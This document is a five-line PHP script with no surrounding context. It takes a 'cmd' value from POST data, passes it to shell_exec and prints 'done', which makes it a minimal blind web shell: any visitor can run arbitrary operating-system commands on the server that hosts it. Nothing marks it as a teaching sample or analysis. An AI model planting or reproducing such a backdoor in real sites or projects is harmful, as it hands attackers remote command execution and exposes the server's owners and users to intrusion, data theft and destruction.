<?php
$cmd = $_POST['cmd'];
$out = shell_exec($cmd);
echo "done";
?>
